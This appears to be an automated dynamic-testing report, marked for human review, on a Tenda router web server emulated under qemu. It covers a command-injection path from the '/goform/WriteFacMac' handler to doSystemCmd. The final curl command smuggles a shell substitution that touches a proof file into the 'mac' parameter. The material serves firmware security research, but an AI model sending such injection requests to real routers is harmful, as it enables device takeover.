# 动态验证（待人工复核）

- 目标：`/home/vboxuser/ac15-rootfs/bin/httpd-ac18`
- 架构 / 运行时：armel / chroot+qemu-arm
- 端口：80
- 对照组：no-crash

> `no-listener` 表示服务没起来，**不是**「没有漏洞」；
> `no-crash` 只表示这一发没打出崩溃，也不等于安全。

## 链 0 · `formWriteFacMac` → doSystemCmd[ci]

- 结论：**未打出崩溃**
- 源：sub_2BA8C(mac) · via `v3` · 端点 `/goform/WriteFacMac`

| 载荷 | 结果 | 细节 |
|---|---|---|
| `mac` = `00:11:22:33:44…（48B）` | 未崩溃 |  |
| `mac` = `00:11:22:33:44…（47B）` | 未崩溃 |  |
| `mac` = `00:11:22:33:44…（47B）` | 未崩溃 |  |
| `mac` = `00:11:22:33:44…（46B）` | 未崩溃 |  |

```
curl -sS -X POST "http://192.168.0.1:80/goform/WriteFacMac" -H "Host: 192.168.0.1:80" -H "Content-Type: application/x-www-form-urlencoded" -H "Connection: close" --data "mac=00%3A11%3A22%3A33%3A44%3A55%27%24%28touch%20/tmp/tenda_dyn_proof%29%27"
```

